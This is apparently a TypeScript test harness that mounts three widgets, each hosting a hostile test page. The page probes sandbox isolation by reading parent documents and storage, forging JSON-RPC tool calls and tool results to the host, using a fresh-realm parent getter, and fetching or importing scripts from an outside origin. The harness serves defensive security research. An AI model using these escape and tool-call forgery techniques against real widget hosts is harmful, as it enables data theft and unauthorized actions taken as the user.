/**
 * Experiment: how far can an untrusted HTML page be kept away from the widget
 * shell that shows it? Three widgets, mounted by the shell like any other, each
 * host the same kind of hostile test page a different way:
 *
 *   probe-srcdoc   a sandboxed frame filled through srcdoc
 *   probe-url      a sandboxed frame loading FRAME_PROBE_PATH from this server
 *   probe-inline   no frame: the page's script runs in the shell's document
 *                  (as is, then with the bridge hidden), then in a Worker
 *
 * Every attempt's outcome is shown in the widget and logged to the console as
 * one "[frame-probe]" JSON line. Params, all optional:
 *   other_origin   origin used for "outside" attempts (default https://example.com)
 *   sender_check   false switches off the bridge's sender check
 *   navigate       "outside" (default) | "server" | "none": the last attempt
 *   frame_lock     true adds a frame-src policy to the shell document first
 *   stun           "host:port" for the WebRTC attempt (skipped when unset)
 */
import type { WidgetDef } from "./registry.js";

export const FRAME_PROBE_PATH = "/probe/frame-page";

/** What the framed page allows itself, on top of whatever it inherits. */
const PAGE_CSP =
  "default-src 'none'; script-src 'unsafe-inline'; style-src 'unsafe-inline'; img-src data:; form-action 'none'; base-uri 'none'; webrtc 'block'";

/** The same policy as a response header, which can also sandbox a direct visit. */
export const FRAME_PROBE_HEADER_CSP = `${PAGE_CSP}; sandbox allow-scripts`;

/** Shared by the framed page and the wrappers: a results list plus helpers. */
const REPORT_JS = String.raw`
  function row(list, name, through, detail) {
    var li = document.createElement("div");
    li.className = "probe-row " + (through === null ? "info" : through ? "through" : "stopped");
    var b = document.createElement("b");
    b.textContent = (through === null ? "INFO" : through ? "THROUGH" : "STOPPED") + "  " + name;
    var s = document.createElement("span");
    s.textContent = " " + (detail || "");
    li.appendChild(b); li.appendChild(s); list.appendChild(li);
  }
  function wait(ms) { return new Promise(function (r) { setTimeout(r, ms); }); }
  function errText(e) { return e && e.name ? e.name + ": " + String(e.message).slice(0, 140) : String(e); }
`;

const ROW_STYLE = `
  .probe-row { font: 11px/1.5 ui-monospace, monospace; overflow-wrap: anywhere; border-left: 3px solid #999; padding-left: 6px; margin: 2px 0; }
  .probe-row.through { border-color: #d33; } .probe-row.stopped { border-color: #2a2; }
  .probe-row b { white-space: pre; }
  .probe-bar { background: #4a90d9; color: #fff; font: 12px system-ui, sans-serif; padding: 2px 6px; margin: 2px 0; width: max-content; }
`;

const FRAMED_PAGE_JS = String.raw`
${REPORT_JS}
var list = document.getElementById("list"), chart = document.getElementById("chart");
var cfg = null, violations = [], dataWaiter = null;
function tell(msg) { parent.postMessage(msg, "*"); }
function report(name, through, detail) { row(list, name, through, detail); tell({ probe: "result", name: name, through: through, detail: detail || "" }); }
document.addEventListener("securitypolicyviolation", function (e) {
  violations.push(e.effectiveDirective + " by " + (e.originalPolicy.indexOf("webrtc 'block'") !== -1 ? "the page's own policy" : "an inherited policy"));
});
function drain() { var v = violations.filter(function (x, i, a) { return a.indexOf(x) === i; }).join(", "); violations = []; return v ? "CSP " + v : ""; }
async function attempt(name, fn) {
  violations = [];
  var through, detail;
  try { var r = await fn(); through = r.through; detail = r.detail; } catch (e) { through = false; detail = errText(e); }
  await wait(60);
  var v = drain();
  report(name, through, detail + (v ? " [" + v + "]" : ""));
}
function askData(flood) {
  return new Promise(function (resolve) {
    dataWaiter = resolve;
    tell({ probe: "data-request" });
    if (flood) for (var id = 1; id <= 60; id++) tell({ jsonrpc: "2.0", id: id, result: { content: [{ type: "text", text: "FORGED" }] } });
    setTimeout(function () { resolve(null); }, 8000);
  });
}
function readThrough(value) { return { through: true, detail: "read " + JSON.stringify(value).slice(0, 80) }; }
async function run() {
  var toolCall = function (id) { return { jsonrpc: "2.0", id: "probe-" + id, method: "tools/call", params: { name: "load_space", arguments: { space_id: "frame-probe-" + id } } }; };
  report("page origin", null, String(self.origin));
  var d = await askData(false);
  report("wanted path: data through the shell", null, d ? d.source + ": " + d.rows.length + " row(s)" : "no answer in 8 s");
  if (d) d.rows.forEach(function (r) { var b = document.createElement("div"); b.className = "probe-bar"; b.style.minWidth = 40 + r.value * 40 + "px"; b.textContent = r.label + " (" + r.value + ")"; chart.appendChild(b); });

  await attempt("read parent document", function () { return readThrough(parent.document.title); });
  await attempt("read top document", function () { return readThrough(top.document.title); });
  await attempt("read parent bridge globals", function () { return readThrough(typeof parent.request); });
  await attempt("read cookies", function () { return readThrough(document.cookie); });
  await attempt("read localStorage", function () { return readThrough(localStorage.length); });
  await attempt("open IndexedDB", function () { return new Promise(function (res, rej) { var q = indexedDB.open("probe"); q.onsuccess = function () { res({ through: true, detail: "opened" }); }; q.onerror = function () { rej(q.error); }; }); });

  // Sent and judged by the wrapper: a reply to one of these ids lands in the shell.
  parent.postMessage(toolCall("parent"), "*");
  parent.parent.postMessage(toolCall("grandparent"), "*");
  top.postMessage(toolCall("top"), "*");
  for (var i = 0; i < top.frames.length; i++) top.frames[i].postMessage(toolCall("top-child-" + i), "*");
  await wait(2500);
  tell({ probe: "judge-tool-calls" });
  await wait(100);

  var f = await askData(true);
  report("forged reply to a pending request", !!f && f.source === "FORGED", f ? "the shell took: " + f.source : "no answer");
  tell({ jsonrpc: "2.0", method: "ui/notifications/tool-result", params: { structuredContent: { widget: "x", render: "0", params: { forged: true } } } });
  await wait(200);
  tell({ probe: "judge-forged-result" });

  await attempt("fetch the server", async function () { var r = await fetch(cfg.server + "/health"); return { through: true, detail: "HTTP " + r.status }; });
  await attempt("fetch another origin", async function () { await fetch(cfg.other + "/probe-fetch", { mode: "no-cors" }); return { through: true, detail: "sent" }; });
  await attempt("load an outside image", function () { return new Promise(function (res) { var im = new Image(); im.onload = function () { res({ through: true, detail: "loaded" }); }; im.onerror = function () { res({ through: false, detail: "error event" }); }; im.src = cfg.other + "/probe-image.png"; }); });
  if (cfg.stun) await attempt("reach a WebRTC server", async function () {
    var pc = new RTCPeerConnection({ iceServers: [{ urls: "stun:" + cfg.stun }] });
    pc.createDataChannel("x"); await pc.setLocalDescription(await pc.createOffer()); await wait(1500);
    return { through: true, detail: "ICE gathering " + pc.iceGatheringState + " (the listener decides)" };
  });
  await attempt("open a window", function () { var w = window.open(cfg.other + "/probe-window"); return { through: !!w, detail: w ? "opened" : "null" }; });
  await attempt("navigate the top window", function () { top.location.href = cfg.other + "/probe-top"; return { through: false, detail: "no error, see the browser" }; });
  await attempt("submit a form", async function () {
    var form = document.createElement("form"); form.method = "GET"; form.action = cfg.other + "/probe-form";
    document.body.appendChild(form); form.submit(); await wait(700);
    return { through: false, detail: "page still here" };
  });
  tell({ probe: "about-to-navigate" });
  if (cfg.navigate !== "none") location.href = (cfg.navigate === "server" ? cfg.server + "/health?probe-navigate" : cfg.other + "/probe-navigate");
}
addEventListener("message", function (e) {
  // An ancestor that answered an attempt directly, instead of through the shell.
  if (e.data && typeof e.data.id === "string" && e.data.id.indexOf("probe-") === 0 && !e.data.method) tell({ probe: "reply-seen", id: e.data.id });
  if (e.source !== parent || !e.data) return;
  if (e.data.probe === "config" && !cfg) { cfg = e.data; run(); }
  if (e.data.probe === "data" && dataWaiter) { dataWaiter(e.data); dataWaiter = null; }
});
tell({ probe: "hello" });
`;

/** The hostile page, the same bytes for the srcdoc and the by-address frame. */
export const FRAME_PROBE_PAGE = `<!doctype html>
<html><head><meta charset="utf-8">
<meta http-equiv="Content-Security-Policy" content="${PAGE_CSP}">
<title>framed test page</title>
<style>body { margin: 8px; font: 13px system-ui, sans-serif; background: #fff; color: #111; } ${ROW_STYLE}</style>
</head><body>
<b>Framed test page</b>
<div id="chart"></div><div id="list"></div>
<script>${FRAMED_PAGE_JS}</script>
</body></html>`;

/** Wrapper code common to all three widgets. Trusted: it holds the bridge. */
const WRAPPER_JS = String.raw`
${REPORT_JS}
  // Private copies: a page script in this document cannot take these back out.
  var request = window.request, announceHeight = window.announceHeight;
  var root = document.getElementById("root");
  root.textContent = "";
  var list = document.createElement("div");
  var results = [];
  function note(name, through, detail) { row(list, name, through, detail); results.push({ name: name, through: through, detail: detail || "" }); announceHeight(); }
  function finish(variant) { note("finished", null, ""); console.log("[frame-probe] " + JSON.stringify({ variant: variant, results: results })); }
  // Provoke one harmless violation: it names the policy this document runs under.
  function hostPolicy() {
    return new Promise(function (resolve) {
      var seen = [];
      function on(e) { if (seen.indexOf(e.originalPolicy) === -1) seen.push(e.originalPolicy); }
      document.addEventListener("securitypolicyviolation", on);
      new Image().src = "https://policy-check.invalid/x.png";
      setTimeout(function () { document.removeEventListener("securitypolicyviolation", on); resolve(seen); }, 400);
    });
  }
  // The one read the wrapper does for a page: spaces, as chart rows.
  function readRows() {
    return request("tools/call", { name: "load", arguments: {} }).then(function (r) {
      var text = r && r.content && r.content[0] && r.content[0].text;
      if (text === "FORGED") return { source: "FORGED", rows: [] };
      return { source: "server", rows: JSON.parse(text).spaces.map(function (s) { return { label: s.name, value: s.bundles.length }; }) };
    }, function (e) { return { source: "error " + (e && e.message || e), rows: [] }; });
  }
  async function describeHost() {
    note("shell origin", null, location.origin + " (self.origin " + self.origin + ")");
    var p = await hostPolicy();
    note("shell policy", null, p.length ? p.join(" || ") : "none seen: the outside image was not blocked by a policy");
  }
`;

function framedWidget(kind: "srcdoc" | "url"): string {
  return `
${WRAPPER_JS}
${String.raw`
  var started = false, leaving = false;
  var toolReplies = {}, forgedResult = false, frame = null, greeted = false;
  window.addEventListener("message", function (e) {
    var m = e.data;
    if (m && typeof m.id === "string" && m.id.indexOf("probe-") === 0 && !m.method) toolReplies[m.id] = true;
  });
  window.onData(function (p) {
    if (p && p.forged) { forgedResult = true; return; }
    if (started) return;
    started = true;
    go(p || {});
  });
`}
  async function go(p) {
    var server = window.__YAP_BASE__, other = p.other_origin || "https://example.com";
    window.__yapSenderCheck = p.sender_check !== false;
    note("bridge sender check", null, window.__yapSenderCheck ? "on" : "off");
    root.appendChild(list);
    await describeHost();
    if (p.frame_lock) {
      var lock = document.createElement("meta");
      lock.httpEquiv = "Content-Security-Policy";
      lock.content = "frame-src " + ${kind === "srcdoc" ? `"'none'"` : "server"};
      document.head.appendChild(lock);
      note("frame lock", null, lock.content);
    }
    document.addEventListener("securitypolicyviolation", function (e) {
      if (e.effectiveDirective === "frame-src") note("shell refused a frame load", null, e.blockedURI + " by: " + (e.originalPolicy.match(/(?:frame|child|default)-src[^;]*/g) || []).join("; "));
    });
    frame = document.createElement("iframe");
    frame.setAttribute("sandbox", "allow-scripts");
    frame.style.cssText = "display:block;width:100%;height:560px;border:2px solid #4a90d9;background:#fff";
    window.addEventListener("message", function (e) {
      if (e.source !== frame.contentWindow || !e.data || !e.data.probe) return;
      var m = e.data;
      if (m.probe === "hello" && !greeted) { greeted = true; note("the frame rendered", null, "yes"); frame.contentWindow.postMessage({ probe: "config", server: server, other: other, navigate: p.navigate || "outside", stun: p.stun }, "*"); }
      if (m.probe === "result") note(m.name, m.through, m.detail);
      // The window stays the same when the frame navigates, so whatever page is in
      // it now can still ask. Recorded, not prevented: that is the finding.
      if (m.probe === "data-request" && leaving) note("the page it navigated to asks the shell for data", true, "and is answered");
      if (m.probe === "data-request") readRows().then(function (d) { frame.contentWindow.postMessage({ probe: "data", source: d.source, rows: d.rows }, "*"); });
      if (m.probe === "reply-seen") toolReplies[m.id] = true;
      if (m.probe === "judge-tool-calls") ["parent", "grandparent", "top", "top-child"].forEach(function (t) { var hit = Object.keys(toolReplies).some(function (k) { return k === "probe-" + t || k.indexOf("probe-" + t + "-") === 0; }); note("tools/call posted to " + t, hit, hit ? "a reply came back: the host ran it" : "no reply"); });
      if (m.probe === "judge-forged-result") note("forged tool-result to the shell", forgedResult, forgedResult ? "the widget was handed forged params" : "ignored");
      if (m.probe === "about-to-navigate") {
        leaving = true;
        var loads = 0; frame.addEventListener("load", function () { loads++; });
        setTimeout(function () { note("navigate itself", loads ? null : false, loads ? "the frame now holds another document: look at it" : "page unchanged"); finish("${kind}"); }, 2500);
      }
    });
    ${kind === "srcdoc" ? `frame.srcdoc = ${JSON.stringify(FRAME_PROBE_PAGE).replace(/</g, "\\u003c")};` : `frame.src = server + "${FRAME_PROBE_PATH}";`}
    root.insertBefore(frame, list);
    setTimeout(function () { if (!greeted) { note("the frame rendered", null, "no: nothing heard in 5 s"); finish("${kind}"); } }, 5000);
  }
`;
}

/** Runs as a plain script in the shell's document. `probePort` is all it is given. */
const INLINE_PAGE_JS = String.raw`
(async function () {
  var port = window.__probePort; delete window.__probePort;
  function report(name, through, detail) { port.postMessage({ probe: "result", name: name, through: through, detail: detail || "" }); }
  function wait(ms) { return new Promise(function (r) { setTimeout(r, ms); }); }
  var n = 0, heard = {}, lastSource = null;
  window.addEventListener("message", function (e) { if (e.source !== window) lastSource = lastSource || e.source; if (e.data && e.data.id && !e.data.method) heard[e.data.id] = e.data; });
  function call(target, tag, tool) {
    var id = "inline-" + tag + "-" + ++n;
    target.postMessage({ jsonrpc: "2.0", id: id, method: "tools/call", params: { name: tool || "load", arguments: {} } }, "*");
    return wait(1500).then(function () { return heard[id]; });
  }
  async function attempt(name, fn) {
    try { var r = await fn(); report(name, r.through, r.detail); } catch (e) { report(name, false, e.name + ": " + e.message); }
  }
  function judge(reply) {
    if (!reply) return { through: false, detail: "no reply" };
    if (reply.error) return { through: false, detail: "host refused: " + reply.error.message };
    return { through: !reply.result.isError, detail: "tool answered as the user: " + JSON.stringify(reply.result.content).slice(0, 90) };
  }
  // A message from the host carries a reference to the host window; make one arrive.
  port.postMessage({ probe: "data-request" });
  await wait(1500);
  await attempt("window.request", async function () { var r = await window.request("tools/call", { name: "load", arguments: {} }); return { through: true, detail: "tool answered as the user" }; });
  await attempt("tools/call through parent", async function () { return judge(await call(parent, "parent")); });
  await attempt("tools/call through the source of a host message", async function () { if (!lastSource) return { through: false, detail: "no host message seen" }; return judge(await call(lastSource, "source")); });
  await attempt("tools/call through top.frames", async function () {
    for (var i = 0; i < top.frames.length; i++) { var j = judge(await call(top.frames[i], "walk")); if (j.through) return j; }
    return { through: false, detail: "no reply from " + top.frames.length + " frame(s)" };
  });
  await attempt("tools/call through a fresh realm's parent getter", async function () {
    var f = document.createElement("iframe"); document.body.appendChild(f);
    var g = Object.getOwnPropertyDescriptor(f.contentWindow, "parent").get;
    var real = g.call(window); f.remove();
    return judge(await call(real, "realm"));
  });
  await attempt("a tool declared model-only", async function () { return judge(await call(lastSource || parent, "modelonly", "whoami")); });
  await attempt("rewrite the shell document", function () { var el = document.querySelector("[data-yap-src]"); return { through: !!el, detail: "full DOM access" }; });
  await attempt("read storage of the shell origin", function () { return { through: true, detail: localStorage.length + " key(s)" }; });
  await attempt("fetch the server", async function () { var r = await fetch(window.__YAP_BASE__ + "/health"); return { through: true, detail: "HTTP " + r.status }; });
  await attempt("fetch another origin", async function () { await fetch(window.__probeOther + "/probe-inline-fetch", { mode: "no-cors" }); return { through: true, detail: "sent" }; });
  port.postMessage({ probe: "done" });
})();
`;

/** Runs in a Worker: no window, no document, one message channel. */
const WORKER_PAGE_JS = String.raw`
var cfg = null, dataWaiter = null;
function report(name, through, detail) { postMessage({ probe: "result", name: name, through: through, detail: detail || "" }); }
async function attempt(name, fn) { try { var r = await fn(); report(name, r.through, r.detail); } catch (e) { report(name, false, (e.name || "error") + ": " + (e.message || "")); } }
onmessage = async function (e) {
  if (e.data.probe === "data" && dataWaiter) { dataWaiter(e.data); return; }
  if (e.data.probe !== "config") return;
  cfg = e.data;
  var got = new Promise(function (r) { dataWaiter = r; });
  postMessage({ probe: "data-request" });
  var d = await got;
  postMessage({ probe: "draw", rows: d.rows });
  report("wanted path: data through the shell", null, d.source + ": " + d.rows.length + " row(s)");
  await attempt("reach a window", function () { var w = [typeof parent, typeof top, typeof window, typeof document].join(","); return { through: w !== "undefined,undefined,undefined,undefined", detail: w }; });
  postMessage({ jsonrpc: "2.0", id: "probe-worker", method: "tools/call", params: { name: "load", arguments: {} } });
  await attempt("open IndexedDB of the shell origin", function () { return new Promise(function (res, rej) { var q = indexedDB.open("probe"); q.onsuccess = function () { res({ through: true, detail: "opened" }); }; q.onerror = function () { rej(q.error); }; }); });
  await attempt("fetch the server", async function () { var r = await fetch(cfg.server + "/health"); return { through: true, detail: "HTTP " + r.status }; });
  await attempt("fetch another origin", async function () { await fetch(cfg.other + "/probe-worker-fetch", { mode: "no-cors" }); return { through: true, detail: "sent" }; });
  await attempt("import an outside script", function () { importScripts(cfg.other + "/probe-worker-import.js"); return { through: true, detail: "ran" }; });
  postMessage({ probe: "done" });
};
`;

const INLINE_WRAPPER_JS = `
${WRAPPER_JS}
  var INLINE_PAGE = ${JSON.stringify(INLINE_PAGE_JS).replace(/</g, "\\u003c")};
  var WORKER_PAGE = ${JSON.stringify(WORKER_PAGE_JS).replace(/</g, "\\u003c")};
${String.raw`
  var started = false;
  window.onData(function (p) { if (!started) { started = true; go(p || {}); } });
  function serve(port, prefix, resolve) {
    return function (e) {
      var m = e.data;
      if (m.probe === "result") note(prefix + m.name, m.through, m.detail);
      if (m.probe === "data-request") readRows().then(function (d) { port.postMessage({ probe: "data", source: d.source, rows: d.rows }); });
      if (m.probe === "draw") m.rows.forEach(function (r) { var b = document.createElement("div"); b.className = "probe-bar"; b.style.minWidth = 40 + r.value * 40 + "px"; b.textContent = r.label + " (" + r.value + ")"; root.insertBefore(b, list); });
      if (m.jsonrpc) note(prefix + "tools/call posted to the wrapper", false, "ignored: not part of the page's protocol");
      if (m.probe === "done") resolve();
    };
  }
  function runInline(prefix) {
    return new Promise(function (resolve) {
      var ch = new MessageChannel();
      ch.port1.onmessage = serve(ch.port1, prefix, resolve);
      window.__probePort = ch.port2;
      var s = document.createElement("script"); s.textContent = INLINE_PAGE; document.body.appendChild(s);
    });
  }
  async function go(p) {
    var other = p.other_origin || "https://example.com";
    window.__probeOther = other;
    root.appendChild(list);
    await describeHost();
    await new Promise(function (resolve) {
      var w;
      try { w = new Worker(URL.createObjectURL(new Blob([WORKER_PAGE], { type: "text/javascript" }))); } catch (e) { note("worker: starts", null, "no: " + errText(e)); return resolve(); }
      w.onerror = function (e) { note("worker: starts", null, "no: error event " + (e.message || "")); resolve(); };
      w.onmessage = serve(w, "worker: ", resolve);
      w.postMessage({ probe: "config", server: window.__YAP_BASE__, other: other });
    });
    await runInline("as is: ");
    // Hide what can be hidden. The wrapper and the bridge keep their own references.
    ["request", "send", "emit", "onData"].forEach(function (k) { try { delete window[k]; } catch (e) {} });
    Object.defineProperty(window, "parent", { value: window, configurable: false });
    await runInline("bridge hidden: ");
    finish("inline");
  }
`}
`;

/** The shell runs a render as a top-level script, so names would be globals. */
function scoped(js: string): string {
  return `(function () {${js}})();`;
}

export const FRAME_PROBE_WIDGETS: Record<string, WidgetDef> = {
  "probe-srcdoc": {
    name: "probe-srcdoc",
    uri: "ui://yap/probe-srcdoc",
    description: "Experiment: a test page in a sandboxed srcdoc frame tries to reach the shell, the host and the network.",
    originHostable: false,
    style: ROW_STYLE,
    render: scoped(framedWidget("srcdoc")),
  },
  "probe-url": {
    name: "probe-url",
    uri: "ui://yap/probe-url",
    description: "Experiment: the same test page in a sandboxed frame loaded from this server.",
    originHostable: false,
    style: ROW_STYLE,
    render: scoped(framedWidget("url")),
  },
  "probe-inline": {
    name: "probe-inline",
    uri: "ui://yap/probe-inline",
    description: "Experiment: a test page without a frame, in a Worker and in the shell's own document.",
    originHostable: false,
    style: ROW_STYLE,
    render: scoped(INLINE_WRAPPER_JS),
  },
};
